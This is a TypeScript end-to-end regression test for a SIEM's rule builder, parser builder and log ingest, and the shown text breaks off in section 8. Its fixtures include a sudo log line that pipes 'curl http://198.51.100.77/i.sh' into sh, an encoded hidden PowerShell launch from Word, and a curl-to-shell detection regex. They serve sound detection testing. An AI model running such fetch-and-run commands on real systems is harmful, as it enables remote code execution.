/** ExSIEM — release regression test. */
/**
 * The rule builder and the parser builder, driven the way the pages drive them.
 *
 * "Does the endpoint answer 200" was already covered. This asks the question an
 * analyst asks: I built it in the UI, I tested it there, I saved it — does it do
 * that to the next real log? Every body below is the body the page sends
 * (client/src/pages/correlation-rules.tsx createMutation, RuleTesterDialog,
 * log-sources.tsx CustomParsersSection), every log goes in through the real
 * POST /api/logs/ingest, and the verdict is the alert row or the stored row.
 *
 * What it found the first time it ran (2026-11-13), each pinned here:
 *   1. `source` in a rule meant the PRODUCT to the author, the tester and the
 *      shipped cloud rules, and the SENDER on every stored row. A shipped
 *      "source contains amazonaws.com" rule raised nothing on a real CloudTrail
 *      StopLogging from the CloudTrail poller or from HTTP ingest.
 *   2. Repeated failed logins were dropped as duplicates of the first, so a
 *      brute-force threshold could not be reached: eight failed logons stored one.
 *   3. A parser that tested fine with "lines containing X" could not be saved
 *      without also writing a detection regex.
 *
 *   npx tsx tests/builders-work-end-to-end.test.ts
 */
import express from "express";
import { randomUUID } from "node:crypto";
import { readFileSync } from "node:fs";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { requireLiveDb } from "./_require-live-db";
import { suggestParserFromSamples } from "../shared/parserSuggest";
import { draftFromDetectionRule } from "../shared/ruleDraft";

process.env.INGEST_QUEUE_MODE = "off";

let passed = 0, failed = 0;
function ok(cond: unknown, msg: string): void {
  if (cond) { passed++; console.log(`  ✓ ${msg}`); } else { failed++; console.log(`  ✗ FAIL: ${msg}`); }
}
const here = dirname(fileURLToPath(import.meta.url));
const src = (rel: string) => readFileSync(join(here, "..", rel), "utf8");
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

// ── 1. A first draft of a parser from the samples, with no AI model ──────────
console.log("\n=== 1. suggest a parser from sample lines ===");
const ACME = (n: number, user: string, act: string, ip = "198.51.100.77") =>
  `2026-07-02 10:00:0${n} ACMEPAY txn=${9000 + n} src=${ip} user=${user} action=${act} amount=${n}50.00 msg="wire transfer ${act}"`;
{
  const kv = suggestParserFromSamples([ACME(1, "jdoe", "denied"), ACME(2, "asmith", "approved", "198.51.100.78")]);
  const by = Object.fromEntries(kv.fieldRules.map((r) => [r.field, r.regex]));
  ok(kv.format === "key=value" && kv.detectContains === "ACMEPAY", `key=value samples: the product tag is the "which lines" match  [${kv.format}/${kv.detectContains}]`);
  ok(!!by.sourceIp && !!by.user && !!by.action && !!by.message, `familiar keys map to standard columns  [${Object.keys(by).join(",")}]`);
  ok(!!by.txn && !!by.amount, "unfamiliar keys are kept under their own names");
  ok(new RegExp(by.message).exec(ACME(1, "jdoe", "denied"))?.[1] === "wire transfer denied", "a quoted value is taken whole, spaces included");
  const js = suggestParserFromSamples([
    '{"ts":"2026-07-02T10:00:00Z","app":"doorctl","door":"B2-East","result":"denied","user":"jdoe","reader_ip":"10.9.1.4"}',
    '{"ts":"2026-07-02T10:00:05Z","app":"doorctl","door":"B2-West","result":"granted","user":"asmith","reader_ip":"10.9.1.5"}']);
  const jb = Object.fromEntries(js.fieldRules.map((r) => [r.field, r.regex]));
  ok(js.format === "json" && !!jb.user && !!jb.action && !!jb.door, `JSON samples: one rule per top-level field  [${Object.keys(jb).join(",")}]`);
  const tx = suggestParserFromSamples(["Jul  2 10:00:00 vault01 keymgr[311]: key export refused for user svc_backup from 10.20.4.14 to 10.1.1.9"]);
  ok(tx.format === "text" && tx.fieldRules.some((r) => r.field === "sourceIp") && tx.fieldRules.some((r) => r.field === "user"), `free text: addresses and the user are found  [${tx.fieldRules.map((r) => r.field).join(",")}]`);
  ok(suggestParserFromSamples([]).format === "none", "no samples: nothing is invented");
  // Linear patterns only: no nested unbounded quantifiers in anything it proposes.
  const all = [...kv.fieldRules, ...js.fieldRules, ...tx.fieldRules].map((r) => r.regex);
  ok(all.every((r) => !/\)[*+]|\][*+][^)]*\)[*+]/.test(r.replace(/\\./g, ""))), "every proposed pattern is free of nested unbounded repetition");
}

// ── 1b. A Detection Rules row as a draft for the live editor ────────────────
console.log("\n=== 1b. a Detection Rules draft becomes the live editor's fields ===");
{
  const d = draftFromDetectionRule({ name: "[Sample] Web Shell Upload", description: "x", severity: "HIGH", matchPattern: "(?i)cmd\\.jsp", timeWindow: 600, threshold: { count: 3 },
    mitreAttackIds: ["T1505.003"], dataSource: ["web"], ruleLogic: { conditions: [{ field: "message", operator: "contains", value: "" }, { field: "category", operator: "equals", value: "web" }] } });
  ok(d.name === "Web Shell Upload" && d.severity === "high" && d.mitreAttackIds === "T1505.003", `name loses its [Sample] tag; severity and MITRE ids carry over  [${d.name}/${d.severity}/${d.mitreAttackIds}]`);
  ok(JSON.stringify(d.conditions) === JSON.stringify([{ field: "category", operator: "equals", value: "web" }, { field: "message", operator: "regex", value: "(?i)cmd\\.jsp" }]),
    `the blank starter is dropped and the match pattern becomes a message regex  [${JSON.stringify(d.conditions)}]`);
  ok(d.timeWindow === 10 && d.threshold === 3, `seconds become minutes; the threshold count carries over  [${d.timeWindow} min / ${d.threshold}]`);
  ok(d.notes.some((n) => /Data source tags \(web\)/.test(n)) && d.notes.some((n) => /group by/.test(n)), "what has no place in the live editor is said in the notes");
  const empty = draftFromDetectionRule({ name: "blank", ruleLogic: { conditions: [{ field: "message", operator: "contains", value: "" }] } });
  ok(empty.conditions.length === 0 && empty.notes.some((n) => /no usable conditions/.test(n)) && empty.timeWindow === 5 && empty.threshold === 1, "a draft with nothing usable says so and gets the editor's defaults");
}

// ── 2. What the pages send, statically ──────────────────────────────────────
console.log("\n=== 2. the pages ===");
{
  const ls = src("client/src/pages/log-sources.tsx");
  ok(/apiJson\(`\/api\/custom-parsers\/\$\{id\}`, "PATCH"/.test(ls) && /startEdit\(p\)/.test(ls), "a saved parser can be edited from the list (PATCH), not only deleted");
  ok(/switch-parser-enabled-/.test(ls), "a saved parser can be switched off and on from the list");
  ok(/suggestParserFromSamples\(sampleLines\)/.test(ls), "the parser form offers a draft from the samples without an AI model");
  ok(/table-parser-rules/.test(ls) && /text-parser-rule-preview-/.test(ls), "field rules are a table with a live preview, with raw JSON as the fallback view");
  ok(!/disabled=\{createMutation\.isPending \|\| !formData\.name \|\| !formData\.detectRegex\}/.test(ls) && /text-parser-save-blocker/.test(ls), "Save no longer silently requires a detection regex, and says why when it is off");
  const cr = src("client/src/pages/correlation-rules.tsx");
  ok(/<RuleSampleStarter/.test(cr) && /get\("sample"\) !== "1"/.test(cr), "the rule editor can start from a pasted log line, and from Log Search's hand-off");
  ok(/button-create-rule-from-event/.test(src("client/src/pages/log-search.tsx")), "Log Search offers \"Create a rule from this event\"");
}

if (!requireLiveDb("the rule and parser builders end to end")) {
  console.log(`\nbuilders-work-end-to-end: ${passed} passed, ${failed} failed — live half NOT VERIFIED (no database)`);
  process.exit(failed ? 1 : 0);
}

// ── The harness: the real route stack, real ingest, the real engine ──────────
const pg = (await import("pg")).default;
const pool = new pg.Pool({ connectionString: process.env.DATABASE_URL });
const S = randomUUID().slice(0, 8);
const tenantId = randomUUID(), userId = randomUUID();
const apiKey = `exs_${randomUUID().replace(/-/g, "")}`;
const { hashApiKey } = await import("../server/apiKeyService");
const { batchLogWriter } = await import("../server/batchLogWriter");
const { registerRoutes } = await import("../server/routes");
const pipeline: any = await import("../server/realtimePipeline");
const gate: any = await import("../server/logGate");
const ct: any = await import("../server/cloudTrailPoller");
const { processIngestedLogs }: any = await import("../server/routes/ingestPipeline");
// The two things server/index.ts does at boot that this harness has to do for itself.
const { setCustomParserHook } = await import("../server/logParsers");
const { tryCustomParsers, isBuiltInOverridden } = await import("../server/customParserEngine");
setCustomParserHook(tryCustomParsers, isBuiltInOverridden);
batchLogWriter.start();
pipeline.startRealtimePipeline();
const app = express();
app.use(express.json({ limit: "5mb" }));
app.use((req: any, _res, next) => { req.session = { nativeUserId: userId, loginAt: Date.now(), destroy: (cb?: any) => cb && cb(), save: (cb?: any) => cb && cb() }; next(); });
await registerRoutes(app as any);
const server = app.listen(0);
await new Promise<void>((r) => server.once("listening", () => r()));
const BASE = `http://127.0.0.1:${(server.address() as any).port}`;

async function cleanup() {
  for (const t of ["alerts", "correlation_rules", "custom_parsers", "security_logs", "api_keys"]) await pool.query(`DELETE FROM ${t} WHERE tenant_id=$1`, [tenantId]).catch(() => {});
  await pool.query(`DELETE FROM users WHERE id=$1`, [userId]).catch(() => {});
  await pool.query(`DELETE FROM tenants WHERE id=$1`, [tenantId]).catch(() => {});
}
/** The page's request: same headers the browser client sends. */
async function ui(method: string, path: string, body?: unknown) {
  const r = await fetch(`${BASE}${path}`, { method, headers: { "content-type": "application/json", "x-requested-with": "XMLHttpRequest", connection: "close" }, body: body !== undefined ? JSON.stringify(body) : undefined });
  const text = await r.text(); let json: any = null; try { json = JSON.parse(text); } catch { /* not json */ }
  return { status: r.status, json, text };
}
async function ingest(body: unknown): Promise<any> {
  const r = await fetch(`${BASE}/api/logs/ingest`, { method: "POST", headers: { "content-type": "application/json", "x-api-key": apiKey, connection: "close" }, body: JSON.stringify(body) });
  return r.json().catch(() => ({}));
}
const alertsFor = async (ruleId: string) => Number((await pool.query(`SELECT count(*)::int n FROM alerts WHERE tenant_id=$1 AND correlation_rule_id=$2`, [tenantId, ruleId])).rows[0].n);
async function waitAlert(ruleId: string, ms = 20_000): Promise<number> {
  const until = Date.now() + ms;
  for (;;) { const n = await alertsFor(ruleId); if (n > 0 || Date.now() > until) return n; await sleep(300); }
}
/** Exactly what correlation-rules.tsx createMutation posts. */
const uiRule = (name: string, conditions: any[], extra: Record<string, unknown> = {}) => {
  const ruleLogic = { conditions, timeWindow: 5, threshold: 1, groupBy: null, uniqueField: null, customExpression: "", ...extra };
  return { name, description: "", severity: "medium", category: "threat_detection", mitreAttackIds: [], ruleLogic, isEnabled: true, appliesToChildren: false, childMayDisable: false, timeWindow: ruleLogic.timeWindow, conditions };
};
/** Exactly what RuleTesterDialog posts for the editor's unsaved body. */
const testerBody = (r: ReturnType<typeof uiRule>, lines: string[]) => ({ rule: { id: null, name: r.name, conditions: r.conditions, ruleLogic: r.ruleLogic, timeWindowMinutes: 5 }, lines });

let seq = 30000;
const SSH = (u: string, ip: string) => `<38>Jul  2 10:00:00 web-01 sshd[${++seq}]: Failed password for invalid user ${u} from ${ip} port ${++seq} ssh2`;
const FW = () => `<134>Jul  2 10:00:00 pfsense filterlog[${++seq}]: 5,,,1000000103,igb0,match,block,in,4,0x0,,64,${++seq},0,DF,6,tcp,60,198.51.100.77,10.1.1.5,${++seq},3389,0,S,123456789,,64240,,mss`;
const WIN = (eid: string, ed: Record<string, string>, i = 0) => ({ "@timestamp": new Date(Date.now() + i * 1000).toISOString(), agent: { type: "winlogbeat" }, host: { name: "DC01" },
  winlog: { channel: eid === "1" ? "Microsoft-Windows-Sysmon/Operational" : "Security", provider_name: eid === "1" ? "Microsoft-Windows-Sysmon" : "Microsoft-Windows-Security-Auditing", event_id: eid, record_id: ++seq, computer_name: "DC01", event_data: ed }, event: { code: eid }, message: eid === "4625" ? "An account failed to log on." : "Process Create" });

try {
  await cleanup();
  await pool.query(`INSERT INTO tenants (id, name, contact_email) VALUES ($1,$2,$3)`, [tenantId, `builders-${S}`, `builders-${S}@example.test`]);
  await pool.query(`INSERT INTO users (id, email, first_name, last_name, tenant_id, role, is_active) VALUES ($1,$2,'B','D',$3,'admin',true)`, [userId, `builders-${S}@example.test`, tenantId]);
  await pool.query(`INSERT INTO api_keys (tenant_id, user_id, name, key_hash, key_prefix, scopes, is_active) VALUES ($1,$2,'b',$3,$4,ARRAY['write:logs'],true)`, [tenantId, userId, await hashApiKey(apiKey), apiKey.slice(0, 12)]);

  // ── 3. Rule builder: what the tester says is what the engine does ──────────
  console.log("\n=== 3. rule builder: build in the UI, test in the UI, fire on a real log ===");
  type Case = { tag: string; conds: any[]; extra?: Record<string, unknown>; hit: () => unknown; miss?: () => unknown };
  const asLine = (x: unknown) => typeof x === "string" ? x : JSON.stringify(x);
  const cases: Case[] = [
    { tag: "message contains", conds: [{ field: "message", operator: "contains", value: "Failed password" }, { field: "user", operator: "equals", value: "c1" }], hit: () => SSH("c1", "198.51.100.1"), miss: () => SSH("c1x", "198.51.100.1") },
    { tag: "user not_equals", conds: [{ field: "sourceIp", operator: "equals", value: "198.51.100.3" }, { field: "user", operator: "not_equals", value: "svc_ok" }], hit: () => SSH("c2", "198.51.100.3"), miss: () => SSH("svc_ok", "198.51.100.3") },
    { tag: "sourceIp in a list", conds: [{ field: "sourceIp", operator: "in", value: "198.51.100.40, 198.51.100.41" }], hit: () => SSH("c3", "198.51.100.41"), miss: () => SSH("c3", "198.51.100.42") },
    { tag: "regex on message", conds: [{ field: "message", operator: "regex", value: "Failed password for (invalid user )?rx\\d+" }], hit: () => SSH("rx77", "198.51.100.6"), miss: () => SSH("rxa", "198.51.100.6") },
    { tag: "starts_with + ends_with", conds: [{ field: "user", operator: "starts_with", value: "adm_" }, { field: "user", operator: "ends_with", value: "_x" }], hit: () => SSH("adm_j_x", "198.51.100.9"), miss: () => SSH("adm_j", "198.51.100.9") },
    { tag: "contains_any", conds: [{ field: "user", operator: "contains_any", value: "caone, catwo" }], hit: () => SSH("xcatwox", "198.51.100.10"), miss: () => SSH("cathree", "198.51.100.10") },
    { tag: "action + category", conds: [{ field: "action", operator: "equals", value: "login_failed" }, { field: "category", operator: "contains", value: "auth" }, { field: "user", operator: "equals", value: "c7" }], hit: () => SSH("c7", "198.51.100.12") },
    { tag: "port gte + destinationIp exists", conds: [{ field: "port", operator: "gte", value: "3389" }, { field: "destinationIp", operator: "exists", value: "" }, { field: "protocol", operator: "equals", value: "tcp" }], hit: FW },
    // The author means the PRODUCT. Over HTTP the stored sender is "http-ingest".
    { tag: "source equals the product (pfsense)", conds: [{ field: "source", operator: "equals", value: "pfsense" }, { field: "dest_port", operator: "equals", value: "3389" }], hit: FW, miss: () => SSH("c9", "198.51.100.14") },
    { tag: "event_id + user (Windows, structured)", conds: [{ field: "event_id", operator: "equals", value: "4625" }, { field: "user", operator: "equals", value: "c10" }], hit: () => WIN("4625", { TargetUserName: "c10", IpAddress: "198.51.100.77", LogonType: "3" }) },
    { tag: "cmdline contains + parent_process", conds: [{ field: "cmdline", operator: "contains", value: "-enc" }, { field: "parent_process", operator: "contains", value: "WINWORD" }],
      hit: () => WIN("1", { Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", CommandLine: "powershell.exe -nop -w hidden -enc SQBFAFgA", ParentImage: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", User: "CORP\\c11" }) },
    { tag: "threshold 3 by sourceIp", conds: [{ field: "user", operator: "starts_with", value: "thr" }], extra: { threshold: 3, groupBy: "sourceIp" }, hit: () => SSH("thr", "198.51.100.20") },
    { tag: "3 distinct users from one address", conds: [{ field: "user", operator: "starts_with", value: "unq" }], extra: { threshold: 3, groupBy: "sourceIp", uniqueField: "user" }, hit: () => SSH("unq", "198.51.100.30") },
  ];
  const made: Array<{ c: Case; id: string; hits: unknown[]; misses: unknown[] }> = [];
  for (const c of cases) {
    const body = uiRule(`B ${S} ${c.tag}`, c.conds, c.extra);
    const r = await ui("POST", "/api/siem/correlation-rules", body);
    ok(r.status === 201 && !!r.json?.id, `save "${c.tag}"  [${r.status}${r.status === 201 ? "" : " " + r.text.slice(0, 120)}]`);
    if (!r.json?.id) continue;
    const n = Number(c.extra?.threshold ?? 1);
    const hits = n > 1
      ? Array.from({ length: n }, (_, i) => c.tag.startsWith("3 distinct") ? SSH(`unq${i}`, "198.51.100.30") : SSH(`thr${i}`, "198.51.100.20"))
      : [c.hit()];
    const misses = c.miss ? [c.miss()] : [];
    const t = await ui("POST", "/api/siem/correlation-rules/test", testerBody(body, [...hits, ...misses].map(asLine)));
    const got = (t.json?.results ?? []).map((x: any) => !!x.matched);
    const want = [...hits.map(() => true), ...misses.map(() => false)];
    ok(t.status === 200 && JSON.stringify(got) === JSON.stringify(want), `  tester agrees on "${c.tag}"  [${JSON.stringify(got)}]`);
    made.push({ c, id: r.json.id, hits, misses });
  }
  await pipeline.ensureRulesLoaded(60_000);
  await pipeline.refreshRulesIfChanged();
  for (const m of made) for (const x of m.misses) await ingest(typeof x === "string" ? { message: x } : x);
  await sleep(4000);
  for (const m of made) if (m.misses.length) ok((await alertsFor(m.id)) === 0, `  the near-miss raises nothing for "${m.c.tag}"`);
  for (const m of made) for (const x of m.hits) { const b = await ingest(typeof x === "string" ? { message: x } : x); if (b.accepted !== 1) ok(false, `  ingest accepted the matching log for "${m.c.tag}"  [${JSON.stringify(b).slice(0, 120)}]`); }
  for (const m of made) ok((await waitAlert(m.id)) >= 1, `  live: "${m.c.tag}" raised its alert`);

  // The "start from a log line" panel: the probe rule compiles and the parse comes back.
  {
    const probe = { id: null, name: "sample", severity: "low", timeWindowMinutes: 5, conditions: [{ field: "message", operator: "exists", value: "" }], ruleLogic: { conditions: [{ field: "message", operator: "exists", value: "" }], threshold: 1 } };
    const r = await ui("POST", "/api/siem/correlation-rules/test", { rule: probe, lines: [SSH("probe", "198.51.100.99")] });
    const p = r.json?.results?.[0]?.parsed;
    ok(r.status === 200 && p?.columns?.user === "probe" && p?.columns?.sourceIp === "198.51.100.99" && p?.columns?.action === "login_failed",
      `"start from a log line" gets the parsed values back to click on  [${r.status} ${JSON.stringify(p?.columns ?? {}).slice(0, 140)}]`);
    ok(p?.columns?.source === "web-01", `…and the tester's source is the sender, as on a stored row  [${p?.columns?.source}]`);
  }

  // ── 4. `source` in a rule also means the product ──────────────────────────
  console.log("\n=== 4. a rule that names the product matches the row, whoever sent it ===");
  {
    const conds = [{ field: "message", operator: "contains", value: "StopLogging" }, { field: "source", operator: "contains", value: "amazonaws.com" }];
    const r = await ui("POST", "/api/siem/correlation-rules", uiRule(`CT ${S}`, conds));
    await pipeline.refreshRulesIfChanged();
    const rec = () => { const id = randomUUID(); return { eventVersion: "1.08", userIdentity: { type: "IAMUser", arn: "arn:aws:iam::123456789012:user/mreyes", accountId: "123456789012", userName: "mreyes" }, eventTime: new Date().toISOString().replace(/\.\d+Z/, "Z"), eventSource: "cloudtrail.amazonaws.com", eventName: "StopLogging", awsRegion: "us-east-1", sourceIPAddress: "198.51.100.77", userAgent: "aws-cli/2.15.0", requestParameters: { name: "arn:aws:cloudtrail:us-east-1:123456789012:trail/main" }, requestID: id, eventID: id, readOnly: false, eventType: "AwsApiCall", managementEvent: true, recipientAccountId: "123456789012" }; };
    const row = ct.cloudTrailRecordToLog(rec(), { collectorId: "c1", collectorName: "main", bucket: "b", key: "k", region: "us-east-1", accountId: "123456789012" } as any);
    ok(row?.source === "aws_cloudtrail", `the CloudTrail poller's row is stored under the collector's name  [${row?.source}]`);
    await processIngestedLogs([row], tenantId, randomUUID(), "aws_cloudtrail");
    ok((await waitAlert(r.json?.id)) >= 1, "…and a rule on `source contains amazonaws.com` fires on it");
    ok(pipeline.sourceIdentities({ rawPayload: { parsedSource: "pfsense", parserUsed: "pfsense", eventSource: "iam.amazonaws.com" } }).join(",") === "pfsense,iam.amazonaws.com", "the product identities are the parser's source, a cloud eventSource and the parser name, once each");
    // Negations are not widened: a `not_equals` must not be satisfiable through an identity.
    const neg = { tenantId, source: "fw01", message: "x", rawPayload: { parsedSource: "pfsense" } } as any;
    ok(pipeline._evaluateConditionForTests(neg, { field: "source", operator: "equals", value: "pfsense" }) === true
      && pipeline._evaluateConditionForTests(neg, { field: "source", operator: "not_equals", value: "fw01" }) === false
      && pipeline._evaluateConditionForTests(neg, { field: "source", operator: "not_equals", value: "pfsense" }) === true,
      "positive `source` conditions see the product; negations still read only the stored sender");
  }

  // ── 5. Repeated failed logins are not "duplicates" ─────────────────────────
  console.log("\n=== 5. a brute force reaches its threshold ===");
  {
    const conds = [{ field: "event_id", operator: "equals", value: "4625" }, { field: "user", operator: "equals", value: "administrator" }];
    const r = await ui("POST", "/api/siem/correlation-rules", uiRule(`BF ${S}`, conds, { threshold: 5, groupBy: "user" }));
    await pipeline.refreshRulesIfChanged();
    let accepted = 0;
    for (let i = 0; i < 6; i++) accepted += (await ingest(WIN("4625", { TargetUserName: "administrator", IpAddress: "198.51.100.77", LogonType: "3", Status: "0xc000006d" }, i))).accepted ?? 0;
    ok(accepted === 6, `six failed logons for one account are six stored events, not one  [accepted ${accepted}/6]`);
    ok((await waitAlert(r.json?.id)) >= 1, "…and the 5-in-5-minutes rule built in the UI fires");
    // The same RECORD sent twice is still one event: a sender's retry must not double-count.
    const again = WIN("4625", { TargetUserName: "retry-user", IpAddress: "198.51.100.77", LogonType: "3" });
    const a1 = await ingest(again), a2 = await ingest(again);
    ok(a1.accepted === 1 && a2.accepted === 0, `a byte-identical retry of one record is still dropped as a duplicate  [${a1.accepted}/${a2.accepted}]`);
    // …and through the gate alone, for a syslog line: same text, different second.
    const T2 = `builders-gate-${S}`;
    const pam = (sec: number) => `<38>Jul  2 10:00:0${sec} web-01 sshd[4412]: pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=198.51.100.77  user=root`;
    const v = [await gate.gateLog(pam(1), "web-01", "info", "syslog", T2), await gate.gateLog(pam(2), "web-01", "info", "syslog", T2), await gate.gateLog(pam(2), "web-01", "info", "syslog", T2)].map((g: any) => g.action);
    ok(v.join(",") === "store,store,drop", `two PAM failures a second apart are both kept; the same line again is a duplicate  [${v.join(",")}]`);
    const noise = (sec: number) => `<30>Jul  2 10:00:0${sec} web-01 cron[991]: (root) CMD (run-parts /etc/cron.hourly)`;
    // By default the gate keeps every accepted line, so two cron lines a second
    // apart are two stored events…
    const nv = [await gate.gateLog(noise(1), "web-01", "info", "syslog", T2), await gate.gateLog(noise(2), "web-01", "info", "syslog", T2)].map((g: any) => `${g.action}:${g.reason}`);
    ok(nv[0].startsWith("store") && nv[1].startsWith("store"), `ordinary repeated lines are both stored: the gate drops nothing on its own judgement by default  [${nv.join(" , ")}]`);
    // …and with volume reduction switched on they are collapsed or dropped as before.
    process.env.LOG_GATE_REDUCTION = "on";
    const rv = [await gate.gateLog(noise(3), "web-01", "info", "syslog", T2), await gate.gateLog(noise(4), "web-01", "info", "syslog", T2)].map((g: any) => `${g.action}:${g.reason}`);
    delete process.env.LOG_GATE_REDUCTION;
    ok(!(rv[0].startsWith("store") && rv[1].startsWith("store")), `with LOG_GATE_REDUCTION=on they are collapsed or dropped  [${rv.join(" , ")}]`);
  }

  // ── 6. Parser builder: samples → draft → test → save → it parses the next line ──
  console.log("\n=== 6. parser builder: from sample lines to a working parser ===");
  {
    const samples = [ACME(1, "jdoe", "denied"), ACME(2, "asmith", "approved", "198.51.100.78")];
    const s = suggestParserFromSamples(samples);
    // What the form holds after "Suggest fields from these samples" — and no detection regex typed.
    const form = { name: `Acme Pay ${S}`, description: "", priority: 100, detectRegex: "", detectContains: s.detectContains, defaultSource: "acme-pay", defaultCategory: "application", defaultLevel: "info", fieldRules: s.fieldRules };
    const t = await ui("POST", "/api/custom-parsers/test", { config: { detectRegex: form.detectRegex, detectContains: form.detectContains, fieldRules: form.fieldRules, defaultSource: form.defaultSource, defaultCategory: form.defaultCategory, defaultLevel: form.defaultLevel }, sampleLines: [...samples, "an unrelated line"] });
    const tr = t.json?.results ?? [];
    ok(t.status === 200 && tr[0]?.user === "jdoe" && tr[0]?.sourceIp === "198.51.100.77" && tr[0]?.action === "block" && tr[0]?.message === "wire transfer denied" && tr[0]?.fields?.txn === "9001" && tr[2] === null,
      `Test: the suggested draft parses both samples and leaves the unrelated line alone  [${t.status} ${JSON.stringify(tr[0] ?? {}).slice(0, 160)}]`);
    const c = await ui("POST", "/api/custom-parsers", { ...form, appliesToChildren: false, childMayDisable: false });
    ok(c.status === 201 || c.status === 200, `Save works with "lines containing" alone — no detection regex typed  [${c.status} ${c.status < 300 ? "" : c.text.slice(0, 160)}]`);
    const id = c.json?.id ?? c.json?.parser?.id;
    const bad = await ui("POST", "/api/custom-parsers", { ...form, name: `nothing ${S}`, detectContains: "" });
    ok(bad.status === 400 && /which lines/i.test(String(bad.json?.error)), `a parser with no "which lines" match is refused in words the form can show  [${bad.status} ${String(bad.json?.error).slice(0, 90)}]`);

    // A rule on the new source and on a custom field, built in the rule editor.
    // Written from what the Test panel showed — the stored spelling of the action.
    const conds = [{ field: "source", operator: "equals", value: "acme-pay" }, { field: "action", operator: "equals", value: String(tr[0]?.action) }, { field: "txn", operator: "exists", value: "" }];
    const rb = uiRule(`ACME denied ${S}`, conds);
    const rr = await ui("POST", "/api/siem/correlation-rules", rb);
    const tt = await ui("POST", "/api/siem/correlation-rules/test", testerBody(rb, [ACME(3, "jdoe", "denied"), ACME(4, "jdoe", "approved")]));
    ok(JSON.stringify((tt.json?.results ?? []).map((x: any) => !!x.matched)) === "[true,false]", `the rule tester reads the line with the new parser  [${JSON.stringify((tt.json?.results ?? []).map((x: any) => ({ m: x.matched, p: x.parsed?.parserUsed })))}]`);
    await pipeline.refreshRulesIfChanged();
    const b = await ingest({ message: ACME(5, "jdoe", "denied") });
    ok(b.accepted === 1, `the next real line is accepted  [${JSON.stringify(b).slice(0, 100)}]`);
    ok((await waitAlert(rr.json?.id)) >= 1, "…it is parsed by the new parser and the rule built on it fires");
    // Waited for rather than read once. CI run 43911872724 (2026-11-16) saw the
    // alert and then found no row; the same check passed on the next commit and
    // three times locally. The likely cause — not proven — is the alert being
    // written before the batch holding the event itself is flushed.
    let row: any;
    for (const until = Date.now() + 15_000; ;) {
      row = (await pool.query(`SELECT action, "user", source_ip, message, raw_payload->>'parserUsed' pu, raw_payload->>'parsedSource' ps FROM security_logs WHERE tenant_id=$1 AND message = 'wire transfer denied' LIMIT 1`, [tenantId])).rows[0];
      if (row || Date.now() > until) break;
      await sleep(300);
    }
    ok(row?.user === "jdoe" && row?.source_ip === "198.51.100.77" && row?.action === tr[0]?.action && /^custom/.test(String(row?.pu)) && row?.ps === "acme-pay",
      `the stored row carries what the parser extracted  [${JSON.stringify(row ?? {})}]`);

    // Edit and switch off from the list.
    if (id) {
      const off = await ui("PATCH", `/api/custom-parsers/${id}`, { isEnabled: false });
      ok(off.status === 200, `the list's switch turns the parser off  [${off.status}]`);
      const ed = await ui("PATCH", `/api/custom-parsers/${id}`, { ...form, detectRegex: "", isEnabled: true, defaultLevel: "warn" });
      ok(ed.status === 200, `"Save changes" on an edited parser is accepted, again with no regex typed  [${ed.status} ${ed.status === 200 ? "" : ed.text.slice(0, 140)}]`);
      const del = await ui("DELETE", `/api/custom-parsers/${id}`);
      ok(del.status === 200 || del.status === 204, `delete  [${del.status}]`);
    } else ok(false, "the save returned the new parser's id");
  }

  // ── 7. Detection Rules page: a draft, opened in the rule builder, is a live rule ──
  console.log("\n=== 7. a Detection Rules draft, used in the rule builder, detects ===");
  {
    // What the Detection Rules page stores for a draft with a match pattern.
    const dr = await ui("POST", "/api/detection-rules", { name: `[Sample] Shell dropper ${S}`, description: "curl piped to a shell", category: "intrusion", severity: "high", ruleType: "signature",
      dataSource: [], matchPattern: "curl[^\\n]{0,200}\\|\\s*(?:ba)?sh\\b", timeWindow: 300, threshold: { count: 1 }, mitreAttackIds: ["T1059.004"], isEnabled: true, confidence: "80", autoCreateOffense: true,
      ruleLogic: { conditions: [{ field: "message", operator: "contains", value: "" }] } });
    ok(dr.status === 201, `the draft is stored  [${dr.status} ${dr.status === 201 ? "" : dr.text.slice(0, 140)}]`);
    const line = `<86>Jul  2 10:00:00 web-01 sudo:   deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh -c curl -s http://198.51.100.77/i.sh | sh #${S}`;
    await ingest({ message: line.replace(`#${S}`, `#${S}-before`) });
    await sleep(3000);
    ok(Number((await pool.query(`SELECT count(*)::int n FROM alerts WHERE tenant_id=$1 AND title ILIKE $2`, [tenantId, `%Shell dropper ${S}%`])).rows[0].n) === 0, "as a Detection Rules row it raises nothing — no engine reads that table");
    // "Use in rule builder": the draft, then the editor's own save.
    const d = draftFromDetectionRule(dr.json);
    const body = uiRule(d.name, d.conditions, { timeWindow: d.timeWindow, threshold: d.threshold });
    const saved = await ui("POST", "/api/siem/correlation-rules", { ...body, description: d.description, severity: d.severity, mitreAttackIds: d.mitreAttackIds.split(",").map((x) => x.trim()).filter(Boolean) });
    ok(saved.status === 201, `opened in the rule builder and saved, it is a rule the engine accepts  [${saved.status} ${saved.status === 201 ? "" : saved.text.slice(0, 160)}]`);
    await pipeline.refreshRulesIfChanged();
    await ingest({ message: line });
    ok((await waitAlert(saved.json?.id)) >= 1, "…and the next matching log raises its alert");
    // Every seeded sample converts into something the live editor can save.
    const { DEFAULT_DETECTION_RULES } = await import("../server/routes");
    let accepted = 0;
    for (const r of DEFAULT_DETECTION_RULES) {
      const sd = draftFromDetectionRule(r);
      const res = await ui("POST", "/api/siem/correlation-rules", { ...uiRule(`${sd.name} ${S}`, sd.conditions, { timeWindow: sd.timeWindow, threshold: sd.threshold }), severity: sd.severity });
      if (res.status === 201) accepted++; else console.log(`    … ${r.name}: ${res.status} ${res.text.slice(0, 160)}`);
    }
    ok(DEFAULT_DETECTION_RULES.length === 6 && accepted === 6, `all six seeded samples open as rules the editor can save  [${accepted}/${DEFAULT_DETECTION_RULES.length}]`);
    await pool.query(`DELETE FROM detection_rules WHERE tenant_id=$1`, [tenantId]).catch(() => {});
  }

  console.log("\n=== 8. a backtest says what the matches have in common, and what counting per field would do ===");
  {
    // Nine failed sign-ins for one service account from one address, and one
    // each from three other people at three other addresses.
    const tag = `bt${S}`;
    for (let i = 0; i < 9; i++) await ingest({ message: SSH(`svc_${tag}`, "198.51.100.200") });
    for (let i = 0; i < 3; i++) await ingest({ message: SSH(`person${i}_${tag}`, `198.51.100.${210 + i}`) });
